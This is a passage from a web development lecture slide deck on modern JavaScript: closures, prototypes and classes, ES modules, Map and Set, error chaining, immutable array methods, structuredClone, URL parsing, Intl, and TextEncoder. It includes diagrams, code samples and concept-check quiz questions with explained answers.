  <text x="230" y="50" text-anchor="middle" font-size="10.5" fill="#0f766e">toggle() missing ➔ walks up [[Prototype]]</text>
  <path d="M230 58 L230 76" stroke="#0d9488" stroke-width="2" fill="none"/>
  <polygon points="230,80 225,72 235,72" fill="#0d9488"/>
  <rect x="20" y="80" width="420" height="44" rx="7" fill="#e0f2fe" stroke="#0284c7" stroke-width="1.8"/>
  <text x="230" y="100" text-anchor="middle" font-size="12.5" font-weight="700" fill="#0c4a6e">Task.prototype: toggle(), summary()</text>
  <text x="230" y="116" text-anchor="middle" font-size="10.5" fill="#0369a1">✅ Methods live here — shared across ALL instances!</text>
  <path d="M230 124 L230 142" stroke="#0284c7" stroke-width="2" fill="none"/>
  <polygon points="230,146 225,138 235,138" fill="#0284c7"/>
  <rect x="20" y="146" width="260" height="40" rx="7" fill="#f1f5f9" stroke="#64748b" stroke-width="1.5"/>
  <text x="150" y="170" text-anchor="middle" font-size="12" font-weight="700" fill="#334155">Object.prototype (.toString)</text>
  <path d="M280 166 L332 166" stroke="#64748b" stroke-width="2" fill="none"/>
  <polygon points="336,166 328,161 328,171" fill="#64748b"/>
  <rect x="336" y="146" width="104" height="40" rx="7" fill="#fee2e2" stroke="#dc2626" stroke-width="1.5"/>
  <text x="388" y="170" text-anchor="middle" font-size="12.5" font-weight="700" fill="#991b1b">null (end)</text>
</svg>
</div>

</div>
</div>
<div class="callout">
🔍 <strong>Visual Intuition:</strong> Closures keep birth-time outer variables alive safely on the Heap; prototype chains let thousands of instances share <code>Class.prototype</code> methods without duplicating functions!
</div>
</div>

<!--
These two diagrams make JavaScript's two foundational Heap-linkage mechanisms concrete. On the left, although createCounter() has finished and popped off the Call Stack, its lexical variable count stays alive on the Heap because the returned inner function preserves a hidden [[Environment]] reference. On the right, calling task.toggle() walks upward from the instance's own properties to Task.prototype (sharing one function copy across all instances), then Object.prototype, terminating at null.
-->

---
<!-- header: '4.2 Functions, Closures, Modules & Prototypes' -->

## 4.2 Native ES Modules (`import` / `export`) & Static Analysis

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Named, Default & Dynamic Imports

```javascript
// store.js — Named exports & one optional default export
export const MAX_ITEMS = 100;
export function formatScore(n) { return `${n}%`; }
export default class SprintStore { /* ... */ }
```

```javascript
// app.js — Static imports (include .js extension in browsers)
import SprintStore, {
  MAX_ITEMS,
  formatScore as fmt,
} from './store.js';

// Dynamic lazy loading (Code Splitting, returns a Promise)
const { exportPdf } = await import('./pdfExporter.js');
```

</div>
<div class="card">

### Five Engineering Advantages of ES Modules

1. **Isolated Module Scope**: Top-level variables stay private to the file—zero `window` pollution.
2. **Strict Mode by Default**: Automatically runs in `'use strict'`; accidental globals throw immediately.
3. **Singleton & Live Bindings**: Each module evaluates once; imports observe read-only live references to exported bindings.
4. **Static Dependency Graph & Tree-Shaking**: Top-level `import`/`export` enables bundlers (Vite/Rollup) to strip unused dead code safely.
5. **Browser CORS Policy**: Serve ES Modules over a local HTTP server (e.g., Live Server) rather than opening raw `file://` URLs.

</div>
</div>
<div class="callout">
📌 <strong>Export Style Tip:</strong> Prefer <strong>Named Exports</strong> for utility libraries to improve IDE autocomplete, refactoring reliability, and tree-shaking; reserve Default Export for a single primary class or component.
</div>
</div>

<!--
Native ES Modules (ESM) standardize modular decomposition across both browsers and Node.js, superseding CommonJS (require) and legacy IIFE patterns. Because top-level import and export declarations are statically analyzable before execution begins, engines and bundlers can build exact dependency graphs, resolve cyclic references cleanly, and eliminate unused exports through tree-shaking. Unlike CommonJS value copies, ESM exports read-only live bindings: updates inside the exporting module immediately reflect across all importers, while importers cannot reassign imported identifiers directly.
-->

---
<!-- header: '4.2 Functions, Closures, Modules & Prototypes' -->

## 4.2 Objects, Prototypes (`[[Prototype]]`) & Modern `class`

<div class="card-deck">
<div class="two-columns">
<div class="card" style="padding:14px 16px;">

### Prototype Chain Lookup (`[[Prototype]]`)

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 470 148" width="100%" role="img" aria-label="Prototype chain lookup diagram from task instance to Task.prototype to Object.prototype and null" style="max-height:152px;display:block;">
  <rect x="8" y="24" width="122" height="96" rx="8" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="69" y="46" text-anchor="middle" font-size="12.5" font-weight="700" fill="#134e4a">task (instance)</text>
  <text x="69" y="68" text-anchor="middle" font-size="11" fill="#334155">title: 'DOM'</text>
  <text x="69" y="86" text-anchor="middle" font-size="11" fill="#334155">#secret: 42</text>
  <text x="69" y="106" text-anchor="middle" font-size="10.5" fill="#0f766e">[[Prototype]] ➔</text>

  <rect x="154" y="24" width="136" height="96" rx="8" fill="#eff6ff" stroke="#0284c7" stroke-width="2"/>
  <text x="222" y="46" text-anchor="middle" font-size="12.5" font-weight="700" fill="#0c4a6e">Task.prototype</text>
  <text x="222" y="68" text-anchor="middle" font-size="11" fill="#334155">summary()</text>
  <text x="222" y="86" text-anchor="middle" font-size="11" fill="#334155">constructor: Task</text>
  <text x="222" y="106" text-anchor="middle" font-size="10.5" fill="#0369a1">[[Prototype]] ➔</text>

  <rect x="314" y="24" width="104" height="96" rx="8" fill="#fffbeb" stroke="#d97706" stroke-width="2"/>
  <text x="366" y="46" text-anchor="middle" font-size="11.5" font-weight="700" fill="#92400e">Object.proto</text>
  <text x="366" y="68" text-anchor="middle" font-size="11" fill="#334155">toString()</text>
  <text x="366" y="86" text-anchor="middle" font-size="11" fill="#334155">valueOf()</text>
  <text x="366" y="106" text-anchor="middle" font-size="10.5" fill="#b45309">[[Proto]] ➔</text>

  <text x="444" y="76" text-anchor="middle" font-size="13" font-weight="700" fill="#dc2626">null</text>
  <path d="M130 72 L152 72 M290 72 L312 72 M418 72 L428 72" stroke="#475569" stroke-width="2"/>
</svg>
</div>

- Accessing `task.summary()` delegates up the `[[Prototype]]` chain until found or `null` is reached (`undefined`).
- **Safe Own-Property Check**: Always prefer ES2022 `Object.hasOwn(obj, key)` over `obj.hasOwnProperty(key)`.

</div>
<div class="card">

### Modern `class`, `#private` Fields & `static`

```javascript
class Task {
  #secretToken; // True language-enforced private field (SyntaxError outside)
  static count = 0;

  constructor(title, token) {
    this.title = title;
    this.#secretToken = token;
    Task.count += 1;
  }

  summary() { return `${this.title} (#${Task.count})`; }
  static isTask(x) { return x instanceof Task; }
}

const t = new Task('Learn Prototypes', 'xyz');
Object.hasOwn(t, 'title');     // true  (own instance property)
Object.hasOwn(t, 'summary');   // false (shared on Task.prototype)
```

</div>
</div>
<div class="callout">
⚠️ <strong>Never Mutate Built-in Prototypes:</strong> Extending <code>Array.prototype</code> or <code>Object.prototype</code> (monkey patching) causes collisions with libraries and future ECMAScript standards.
</div>
</div>

<!--
Unlike class-copy inheritance in Java or C++, JavaScript uses prototypal delegation: instances link to shared prototype objects via an internal [[Prototype]] chain terminating at null. ES6 class syntax provides cleaner, strict-mode sugar over constructor functions and prototype sharing—methods defined in a class body live once on ClassName.prototype rather than duplicating per instance. ES2022 standardized hash-prefixed private fields (#secretToken) enforced at the language grammar level and inaccessible to reflection, alongside Object.hasOwn(obj, prop) which safely inspects own properties even on null-prototype dictionaries such as those returned by Object.groupBy().
-->

---
<!-- header: '4.2 Functions, Closures, Modules & Prototypes' -->

## 4.2 Modern Collections: `Map` & `Set` vs Plain Objects & Arrays

<div class="card-deck">
<div class="two-columns">
<div class="card">

### `Map` vs Plain Object `{}`

| Dimension | `Map` (Dynamic Lookup ✅) | Plain Object `{}` |
| :--- | :--- | :--- |
| **Key Types** | **Any type** (objects, DOM, numbers) | Strings or `Symbol` only |
| **Prototype Safety** | **Zero collision** (no `toString` key) | Inherits `Object.prototype` |
| **Entry Count** | `map.size` (`O(1)`) | `Object.keys(o).length` (`O(N)`) |
| **Frequent Add/Del** | Optimized hash table | De-optimizes V8 Hidden Classes |
| **JSON Serialization** | Convert via `Object.fromEntries(m)` | Direct `JSON.stringify(o)` ✅ |

```javascript
const cache = new Map();
cache.set(domButton, { clicks: 0 }); // Use DOM nodes directly as keys!
cache.get(domButton).clicks += 1;
```

</div>
<div class="card">

### `Set` Unique Collections & Modern Set Operations

```javascript
// 1. O(1) membership test + one-line deduplication (keeps order)
const tags = ['js', 'dom', 'js', 'async', 'dom'];
const uniqueTags = [...new Set(tags)]; // ['js', 'dom', 'async']

const allowed = new Set(['todo', 'doing', 'done']);
allowed.has('done'); // O(1) vs Array.includes() O(N) scan

// 2. Native Set math methods (Baseline 2024+)
const a = new Set(['es6', 'dom', 'async']);
const b = new Set(['dom', 'react']);
a.intersection(b); // Set {'dom'}
a.union(b);        // Set {'es6', 'dom', 'async', 'react'}
a.difference(b);   // Set {'es6', 'async'}
```

- **Leak-Free Metadata**: Use `WeakMap` / `WeakSet` when associating metadata with DOM nodes so entries garbage-collect automatically when nodes are removed.

</div>
</div>
<div class="callout">
🎯 <strong>Collection Selection Rule:</strong> Use <strong>plain objects <code>{}</code></strong> for fixed-schema JSON records; use <strong><code>Map</code></strong> for dynamic dictionaries or non-string keys; use <strong><code>Set</code></strong> for deduplication and <code>O(1)</code> membership checks.
</div>
</div>

<!--
Historically, JavaScript programmers overloaded plain objects as hash maps and arrays as sets, inviting key-coercion bugs (numeric 1 colliding with string '1'), prototype-pollution risks (keys like constructor or __proto__), hidden-class deoptimizations during frequent deletions, and O(N) membership checks. ES6 Map and Set implement true insertion-ordered hash tables with amortized O(1) lookup, insertion, and deletion. Modern browsers further support mathematical Set methods (union, intersection, difference), while WeakMap and WeakSet hold weak object keys to prevent memory leaks when attaching auxiliary metadata to transient DOM elements.
-->

---
<!-- header: '4.2 Functions, Closures, Modules & Prototypes' -->

## 4.2 Defensive Error Handling: `try/catch/finally`, Subclasses & `{ cause }`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Structured Exceptions & Custom `Error` Subclasses

```javascript
class HttpError extends Error {
  constructor(status, url, options) {
    super(`HTTP ${status} on ${url}`, options);
    this.name = 'HttpError';
    this.status = status;
  }
}

try {
  renderData(parsePayload(raw));
} catch (err) {
  if (err instanceof HttpError && err.status === 404) {
    showNotFoundBanner();
  } else { throw err; } // Re-throw unexpected bugs
} finally {
  hideLoadingSpinner(); // Always runs on success/fail
}
```

</div>
<div class="card">

### ES2022 Error Chaining (`{ cause: err }`)

```javascript
async function loadUserProfile(id) {
  try {
    return await fetchJson(`/api/users/${id}`);
  } catch (networkErr) {
    // Add domain context while preserving the original root stack trace
    throw new Error(`Failed to load profile for user #${id}`, {
      cause: networkErr,
    });
  }
}
```

- **Why `{ cause }` Matters**:
  - Surfaces clear domain-level messages to callers while preserving the complete underlying `TypeError` or `TimeoutError` chain in `err.cause`.
- **Never Swallow Errors Silently**: Avoid empty `catch {}` blocks unless implementing an explicit fallback (e.g., corrupted `localStorage` recovery).

</div>
</div>
<div class="callout">
🛡️ <strong>Fault-Tolerance Discipline:</strong> Separate <strong>operational errors</strong> (timeout, 404, bad user input ➔ graceful UI fallback) from <strong>programmer bugs</strong> (<code>TypeError</code> ➔ surface and fix promptly).
</div>
</div>

<!--
Robust exception handling distinguishes production applications from brittle demos. In JavaScript, finally blocks execute unconditionally after try or catch—even across return statements—making them ideal for releasing UI locks or hiding loading indicators. Subclassing built-in Error (e.g., HttpError or ValidationError) enables clean instanceof branching without fragile string matching. ES2022 standardized the options object { cause: err } on Error constructors, solving the long-standing problem of lost stack traces when wrapping low-level network exceptions in higher-level domain errors.
-->

---
<!-- header: '4.2 Functions, Closures, Modules & Prototypes' -->

## Concept Check Question (CCQ 2)

<div class="ccq-columns">
<div class="ccq-text">

Inspect the snippet combining closures, `Map`, and arrow functions below. Which statement accurately describes its behavior?

```javascript
function makeTracker(prefix) {
  const hits = new Map();
  return {
    log: (key) => {
      const next = (hits.get(key) ?? 0) + 1;
      hits.set(key, next);
      return `${prefix}:${next}`;
    },
  };
}
const t = makeTracker('UI');
console.log(t.log('btn'), t.log('btn'), t.hits);
```

- **A.** Logs `'UI:1' 'UI:1' Map(1)` because `t.log()` creates a fresh `hits` map on each call while exposing `t.hits` publicly.
- **B.** Logs `'UI:1' 'UI:2' undefined` because `log` retains private `hits` via closure while `t` has no public `hits` property.
- **C.** Throws a `TypeError` at runtime because an arrow function cannot read an enclosing `const` variable inside its lexical scope.
- **D.** Logs `'UI:NaN' 'UI:NaN' undefined` because `hits.get('btn')` initially returns `undefined` and `??` coerces it to `NaN`.

</div>
<div class="ccq-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">🔐</div>
<strong>CCQ 2</strong><br>
Closure State Capture<br>
<code>Map</code> Lookup<br>
Private Encapsulation
</div>
</div>
</div>

<!--
This question evaluates integrated understanding of lexical closures, Map lookups, and nullish coalescing. Invoking makeTracker('UI') allocates a private Lexical Environment in the Heap holding prefix ('UI') and a Map instance hits. Because the returned object exposes only the log arrow function and never attaches hits as a property, reading t.hits produces undefined (true encapsulation). On the first t.log('btn') call, hits.get('btn') returns undefined, coalesces to 0 via ??, increments to 1, stores 1 in the Map, and returns 'UI:1'. On the second call, the closure reuses the same retained Map instance, advancing the count to 'UI:2'. Correct answer: B.
-->

---
<!-- _class: lead -->
<!-- header: '4.3 Functional Pipelines & Modern Primitives' -->

# 4.3 Functional Pipelines & Modern Primitives
### Higher-Order Arrays, Immutability, `structuredClone()`, `groupBy()` & `Intl`

> Leverage ECMAScript and Web platform primitives directly to write pure, bug-resistant transformations with zero bloat.

<!--
Section 4.3 (Slides 19 through 25) covers modern functional data processing and built-in platform primitives: declarative higher-order array pipelines, why immutability prevents aliasing bugs and prepares state for frontend frameworks, ES2023 non-mutating array copying methods, structuredClone() deep cloning and its boundaries, ES2024 Object.groupBy() / Map.groupBy() alongside URL and URLSearchParams, and native Intl formatting and TextEncoder/TextDecoder UTF-8 handling, concluding with CCQ 3.
-->

---
<!-- header: '4.3 Functional Pipelines & Modern Primitives' -->

## 4.3 Higher-Order Array Pipeline: `map`, `filter`, `reduce` & Queries

<div class="card-deck">
<div class="two-columns-64">
<div class="card">

### Declarative Pipelines Over Imperative `for` Loops

```javascript
const tasks = [
  { id: 1, title: 'ES6',  tags: ['core'], pri: 5, done: true },
  { id: 2, title: 'DOM',  tags: ['ui', 'sec'], pri: 4, done: false },
  { id: 3, title: 'XSS',  tags: ['sec'], pri: 5, done: true },
];

// 1. filter + map return fresh arrays with zero side effects
const urgentTitles = tasks
  .filter((t) => !t.done && t.pri >= 4)
  .map((t) => `[P${t.pri}] ${t.title}`);

// 2. reduce folds to a scalar (ALWAYS supply an initial value!)
const totalPri = tasks.reduce((sum, t) => sum + t.pri, 0);

// 3. flatMap flattens nested arrays; findLast searches from tail
const allTags = tasks.flatMap((t) => t.tags);
const latestDone = tasks.findLast((t) => t.done); // id: 3
```

</div>
<div class="card">

### Higher-Order Method Quick Reference

| Method | Return Shape | Primary Use Case |
| :--- | :--- | :--- |
| `filter()` | New Array (`≤ N`) | Predicate filtering, search |
| `map()` | New Array (`= N`) | Projection, building nodes |
| `reduce()` | Single Value | Summation, scalar metrics |
| `find()` / `findLast()` | First / Last Match | Lookup by ID or latest state |
| `some()` / `every()` | `boolean` (short-circuit) | Existence & universal checks |
| `flatMap()` | Flattened Array | Collect nested tags/children |

- **Pure Functions**: Deterministic output for identical inputs without mutating external variables or source records.

</div>
</div>
<div class="callout">
💡 <strong>Performance & Intent Tip:</strong> To test whether at least one item matches, call <code>some()</code> (short-circuits on first hit) instead of allocating an array via <code>filter(...).length &gt; 0</code>!
</div>
</div>

<!--
Declarative higher-order array methods express transformation intent directly—filtering, mapping, flattening, and folding—without manual loop counters or external mutable accumulators. ES2019 flatMap() fuses map and one-level flattening into a single pass, while ES2023 findLast() and findLastIndex() scan from the end without cloning or reversing the array. Always pass an explicit initial accumulator to reduce() to avoid TypeErrors on empty arrays, and prefer Object.groupBy() over complex reduce() buckets for improved clarity and prototype safety.
-->

---
<!-- header: '4.3 Functional Pipelines & Modern Primitives' -->

## Interactive Lab: Immutable Data Pipeline (`filter` ➔ `map` ➔ `reduce`)

<div class="web-lab-stage" id="ch04-pipe-lab">
<div class="web-lab-toolbar">
  <button type="button" class="web-lab-btn is-active" data-pipe-filter="all">All Categories (4)</button>
  <button type="button" class="web-lab-btn" data-pipe-filter="todo">Todo Only</button>
  <button type="button" class="web-lab-btn" data-pipe-filter="done">Done Only</button>
  <button type="button" class="web-lab-btn" data-pipe-bonus="0">+0 Bonus</button>
  <button type="button" class="web-lab-btn is-active" data-pipe-bonus="10">⚡ map +10 Bonus</button>
</div>
<div class="web-lab-grid-55">
<div class="web-lab-panel">
  <h3>1. Immutable Source vs. Live Pipeline Stages</h3>
  <div style="font-size:12.5px;font-weight:700;color:#475569;">🔒 Original <code>tasks</code> (never mutated by <code>.push()</code> / <code>.sort()</code>):</div>
  <div class="web-lab-console" data-pipe-src style="min-height:66px;"></div>
  <div style="font-size:12.5px;font-weight:700;color:#0f766e;">Step 1 <code>.filter(...)</code> Result:</div>
  <div class="el-queue-box" data-pipe-filtered></div>
  <div style="font-size:12.5px;font-weight:700;color:#6d28d9;">Step 2 <code>.map(...)</code> Projected Scores:</div>
  <div class="el-queue-box" data-pipe-mapped></div>
</div>
<div class="web-lab-panel">
  <h3>2. <code>reduce()</code> Output &amp; Live Executed Code</h3>
  <div class="sel-meta-row" style="display:flex;gap:8px;flex-wrap:wrap;">
    <span class="web-lab-badge" data-pipe-count>Matched: 4 items</span>
    <span class="web-lab-badge is-warn" data-pipe-sum>reduce sum = 390</span>
  </div>
  <div class="web-lab-console" data-pipe-code style="min-height:142px;"></div>
  <div class="callout" style="font-size:13.5px;padding:8px 12px;margin-top:auto;">
    💡 <strong>Observe:</strong> Every filter or bonus change computes a <strong>brand-new derived view</strong> while the original <code>tasks</code> array stays untouched!
  </div>
</div>
</div>
</div>

<!--
This interactive pipeline simulator visualizes unidirectional, pure functional transformations over arrays. Students toggle filter predicates and map bonuses to watch intermediate elements flow through .filter(), .map(), and .reduce() while confirming that the original tasks source array remains completely immutable—directly foreshadowing React useMemo and Vue computed derived state in Chapter 05.
-->

---
<!-- header: '4.3 Functional Pipelines & Modern Primitives' -->

## 4.3 Why Immutability Matters & ES2023 Copying Methods

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Mutating Legacy vs ES2023 Copying Methods

| Legacy (Mutates In Place ⚠️) | ES2023 Copying Method (Safe ✅) |
| :--- | :--- |
| `arr.sort(cmp)` | `arr.toSorted(cmp)` |
| `arr.reverse()` | `arr.toReversed()` |
| `arr.splice(i, n, ...x)` | `arr.toSpliced(i, n, ...x)` |
| `arr[i] = val` | `arr.with(i, val)` (supports `-1`) |

```javascript
// Source `tasks` stays untouched — no `[...tasks].sort()` boilerplate!
const byPri = tasks.toSorted((a, b) => b.pri - a.pri);
const reversed = tasks.toReversed();
const updated = tasks.with(0, { ...tasks[0], done: true });
const removed = tasks.toSpliced(1, 1); // Immutable delete at index 1
```

</div>
<div class="card">

### Three Engineering Payoffs of Immutability

1. **Zero Aliasing Side Effects**: Sorting or filtering a view never silently corrupts the canonical dataset shared by other UI panels.
2. **Trivial Undo / Redo History**: Keeping prior state references makes time-travel snapshots straightforward and predictable.
3. **Framework Readiness (Ch05 React / Vue)**:
   - Modern UI frameworks rely on **reference equality (`Object.is(prev, next)`)** to detect state updates.
   - Mutating an array in place with `tasks.sort()` keeps the same reference, causing React to skip re-rendering!

</div>
</div>
<div class="callout">
⚠️ <strong>Classic Sorting Trap:</strong> <code>[10, 2, 1].toSorted()</code> without a comparator sorts lexicographically by UTF-16 string order into <code>[1, 10, 2]</code>! Always pass <code>(a, b) =&gt; a - b</code> for numbers.
</div>
</div>

<!--
Immutability is foundational both for bug-free vanilla JavaScript and for reactive frontend frameworks introduced in Chapter 05. Legacy in-place mutators (sort, reverse, splice) frequently trigger subtle state-aliasing defects when multiple components read the same array reference, and they break reference-based change detection in React. ES2023's Change Array by Copy specification added toSorted(), toReversed(), toSpliced(), and with() (which accepts negative indices such as -1). Remember that all four create shallow array copies—producing a fresh array container while preserving existing object references inside—and numeric sorting still requires an explicit numeric comparator.
-->

---
<!-- header: '4.3 Functional Pipelines & Modern Primitives' -->

## 4.3 Deep Cloning: `structuredClone()` vs JSON Round-Tripping

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Why Retire `JSON.parse(JSON.stringify(x))`?

| Value Type | `JSON` Round-Trip | `structuredClone()` ✅ |
| :--- | :---: | :---: |
| `Date` instances | Degrades to ISO string ❌ | Preserves `Date` ✅ |
| `Map` / `Set` / `RegExp` | Collapses to empty `{}` ❌ | Preserves structure ✅ |
| `undefined` / `NaN` | Dropped or turned to `null` ❌ | Preserved intact ✅ |
| Circular references | Throws `TypeError` ❌ | Clones graph safely ✅ |
| `ArrayBuffer` / `Blob` | Lost / unsupported ❌ | Supported & transferable ✅ |

```javascript
const state = { at: new Date(), tags: new Set(['js']), self: null };
state.self = state; // Cyclic reference
const snapshot = structuredClone(state); // ✅ Full deep clone
```

</div>
<div class="card">

### Non-Cloneable Limits (`DataCloneError`)

Passing non-serializable host or executable types throws a **`DataCloneError` (`DOMException`)**:

- ❌ **Functions** and methods (including arrow callbacks)
- ❌ **DOM Nodes** (`HTMLElement`, `Event`)
- ❌ **`Symbol`, `Promise`, `Proxy`, `WeakMap`**
- ⚠️ **Class Prototypes**: Custom `class` instances lose their prototype chain, `#private` fields, and getters/setters when cloned.

```javascript
// Best practice: keep app state as plain data for effortless snapshots
const undoStack = [];
undoStack.push(structuredClone(sprintState));
```

</div>
</div>
<div class="callout">
💡 <strong>State Design Principle:</strong> Model application state as <strong>plain serializable data</strong> (objects, arrays, primitives, <code>Date</code>/<code>Map</code>/<code>Set</code>)—free of DOM references or functions—for seamless cloning and persistence.
</div>
</div>

<!--
Shallow copies via spread syntax leave nested objects shared by reference, necessitating true deep cloning for undo snapshots or isolated state drafts. Historically, developers abused JSON.parse(JSON.stringify(obj)), which silently converts Dates into strings, wipes Maps/Sets/RegExps to empty objects, drops undefined keys, converts NaN to null, and crashes on circular graphs. The global structuredClone() API implements the HTML Structured Clone Algorithm natively without string serialization overhead, preserving rich built-in types and cyclic references while defining clear non-cloneable boundaries for executable functions, DOM nodes, and custom prototypes.
-->

---
<!-- header: '4.3 Functional Pipelines & Modern Primitives' -->

## 4.3 Collection Grouping & URL Parsing: `Object.groupBy()` & `URLSearchParams`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### ES2024 Grouping: `Object.groupBy()` / `Map.groupBy()`

```javascript
// 1. One-line grouping by string key (replaces verbose reduce())
const byCat = Object.groupBy(tasks, (t) => t.cat);
const domItems = byCat['dom'] ?? [];

// ⚠️ Returns a null-prototype object (immune to prototype collisions)
Object.hasOwn(byCat, 'dom'); // ✅ Safe
// byCat.hasOwnProperty('dom'); // ❌ TypeError!

// 2. Use Map.groupBy() when keys are objects, booleans, or numbers
const byStatus = Map.groupBy(tasks, (t) => t.done);
byStatus.get(true); // Lookup directly with boolean key
```

</div>
<div class="card">

### Standard Query Handling: `URL` + `URLSearchParams`

```javascript
// 1. Parse current query ?cat=dom&q=xss&tag=a&tag=b
const params = new URLSearchParams(window.location.search);
const cat = params.get('cat') ?? 'all';
const allTags = params.getAll('tag'); // ['a', 'b']

// 2. Build/update full URLs via new URL() (auto percent-encoding)
const api = new URL('https://api.example.com/tasks');
api.searchParams.set('cat', 'dom');
api.searchParams.set('q', 'C++ & JS');
// ➔ https://api.example.com/tasks?cat=dom&q=C%2B%2B+%26+JS

// 3. Sync active filters into browser URL without page reload
history.replaceState(null, '', `?${params.toString()}`);
```

</div>
</div>
<div class="callout">
📌 <strong>Common Mistake:</strong> Never pass a full URL string like <code>'https://...?a=1'</code> directly into <code>new URLSearchParams()</code> (the protocol becomes part of the first key!); always use <code>new URL(fullUrl).searchParams</code>.
</div>
</div>

<!--
ES2024 standardized Object.groupBy() and Map.groupBy() to eliminate repetitive manual reduce() grouping loops. Crucially, Object.groupBy() returns a null-prototype object (Object.create(null)) so data keys such as constructor or toString never collide with Object.prototype; callers must inspect membership using Object.hasOwn() rather than hasOwnProperty(). Alongside grouping, the WHATWG URL and URLSearchParams interfaces replace brittle split('&') query parsing, accurately handling repeated parameters via getAll(), preserving embedded equals signs in Base64 values, and applying standard application/x-www-form-urlencoded encoding automatically.
-->

---
<!-- header: '4.3 Functional Pipelines & Modern Primitives' -->

## 4.3 Modern Text & Binary Helpers: `Intl` Formatting & `TextEncoder`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Native Internationalization: `Intl` API (Zero Libraries)

```javascript
// 1. Locale-aware currency & number formatting
const usd = new Intl.NumberFormat('en-US', {
  style: 'currency',
  currency: 'USD',
});
usd.format(12850.5); // '$12,850.50'

// 2. Date/time & relative-time formatting (replaces moment.js)
const dt = new Intl.DateTimeFormat('en-US', {
  dateStyle: 'medium',
  timeStyle: 'short',
});
dt.format(new Date('2026-10-15T14:30:00'));

const rtf = new Intl.RelativeTimeFormat('en', { numeric: 'auto' });
rtf.format(-1, 'day'); // 'yesterday'
```

</div>
<div class="card">

### UTF-8 Byte Encoding: `TextEncoder` / `TextDecoder`

```javascript
// Convert JS UTF-16 string into standard UTF-8 Uint8Array bytes
const encoder = new TextEncoder();
const bytes = encoder.encode('Web 網頁 🚀');
console.log(bytes.byteLength); // 15 bytes (CJK=3B, Emoji=4B)

// Decode UTF-8 byte streams back to strings (Streams / WebCrypto)
const decoder = new TextDecoder('utf-8');
const text = decoder.decode(bytes); // 'Web 網頁 🚀'
```

- **Practical Use Cases**:
  - Measure exact **UTF-8 payload byte size** (unlike UTF-16 `str.length`).
  - Hash strings via `crypto.subtle.digest('SHA-256', bytes)`.
  - Decode incremental `fetch()` `ReadableStream` chunks (e.g., streaming AI token responses).

</div>
</div>
<div class="callout">
💡 <strong>Leaner Bundles:</strong> Reaching first for native <code>Intl.*</code>, <code>structuredClone()</code>, <code>URLSearchParams</code>, and <code>TextEncoder</code> eliminates tens of kilobytes of legacy utility dependencies.
</div>
</div>

<!--
The ECMA-402 Internationalization API (Intl) provides built-in, locale-accurate formatting for currencies, percentages, dates, relative times, lists, and locale-sensitive collation without shipping external localization libraries—reuse formatter instances across loops for optimal performance. At the binary boundary, JavaScript strings are UTF-16 code-unit sequences (where surrogate pairs such as emoji report length 2), whereas network protocols and cryptographic APIs operate on UTF-8 byte buffers. TextEncoder and TextDecoder cleanly bridge strings and Uint8Array buffers for Web Crypto hashing and streaming fetch responses.
-->

---
<!-- header: '4.3 Functional Pipelines & Modern Primitives' -->

## Concept Check Question (CCQ 3)

<div class="ccq-columns">
<div class="ccq-text">

Inspect the modern JavaScript data-handling snippet below. Which statement accurately describes the console output?

```javascript
const a = [{ id: 1, p: 2 }, { id: 2, p: 5 }];
const b = a.toSorted((x, y) => y.p - x.p);
const c = structuredClone(a);
const u = new URL('https://ex.edu/q?tag=js');
u.searchParams.set('tag', 'dom');
console.log(a[0].id, b[0].id, a[0] === b[1], a[0] === c[0], u.search);
```

- **A.** Logs `2 2 true false '?tag=js&tag=dom'` because `toSorted()` mutates `a` in place and `set()` appends duplicate keys.
- **B.** Logs `1 2 true false '?tag=dom'` because `toSorted()` shallow-copies, `structuredClone()` deep-clones, and `set()` overwrites existing keys.
- **C.** Logs `1 2 false false '?tag=dom'` because both `toSorted()` and `structuredClone()` recursively deep-clone every element object.
- **D.** Throws a `DataCloneError` at runtime because `structuredClone()` cannot serialize an array containing plain object elements.

</div>
<div class="ccq-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">📦</div>
<strong>CCQ 3</strong><br>
Shallow <code>toSorted()</code><br>
<code>structuredClone()</code><br>
<code>URLSearchParams</code>
</div>
</div>
</div>

<!--
This concept check verifies three interlocking semantics from Section 4.3: (1) a.toSorted(...) returns a fresh array without mutating source array a (so a[0].id stays 1 while b[0].id is 2), yet it copies element references shallowly so a[0] === b[1] evaluates to true; (2) structuredClone(a) recursively allocates independent deep copies of every plain object element, making a[0] === c[0] false; (3) URLSearchParams.prototype.set('tag', 'dom') replaces all existing values for 'tag' (unlike append() which adds a second value), yielding '?tag=dom'. Correct answer: B.
-->

---
<!-- _class: lead -->
<!-- header: '4.4 Deep DOM, Safe Rendering & Styling' -->

# 4.4 Deep DOM, Safe Rendering & Styling
### DOM Traversal, Atomic Updates, XSS Defense & Clean JS ⇄ CSS Bridges

> The DOM is both the sole programmatic interface to the browser screen and the primary front line of client-side security.

<!--
Section 4.4 (Slides 26 through 33) examines production-grade DOM engineering: static NodeLists versus live HTMLCollections and element traversal axes, batched node construction using createElement(), <template>, DocumentFragment, and atomic replaceChildren(), DOM-based Cross-Site Scripting (DOM XSS) attack surfaces reinforced by an interactive simulator, HTML attribute versus DOM property synchronization with dataset and classList, and clean JS-to-CSS communication via CSS custom properties, native <dialog>, and inert, concluding with CCQ 4.
-->

---
<!-- header: '4.4 Deep DOM, Safe Rendering & Styling' -->

## 4.4 DOM Selection & Traversal: Static `NodeList` vs Live `HTMLCollection`

<div class="card-deck">
<div class="two-columns">
<div class="card" style="padding:14px 16px;">

### Four Core Element Traversal Axes

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 460 176" width="100%" role="img" aria-label="DOM element traversal diagram showing parentElement and closest upward, children downward, and previous/nextElementSibling horizontally" style="max-height:178px;display:block;">
  <rect x="148" y="8" width="164" height="34" rx="7" fill="#f0fdfa" stroke="#0d9488" stroke-width="1.8"/>
  <text x="230" y="30" text-anchor="middle" font-size="12" font-weight="700" fill="#134e4a">ul#task-list (ancestor)</text>

  <rect x="148" y="64" width="164" height="38" rx="7" fill="#ccfbf1" stroke="#0f766e" stroke-width="2.2"/>
  <text x="230" y="88" text-anchor="middle" font-size="12.5" font-weight="700" fill="#134e4a">li.task-item (current el)</text>

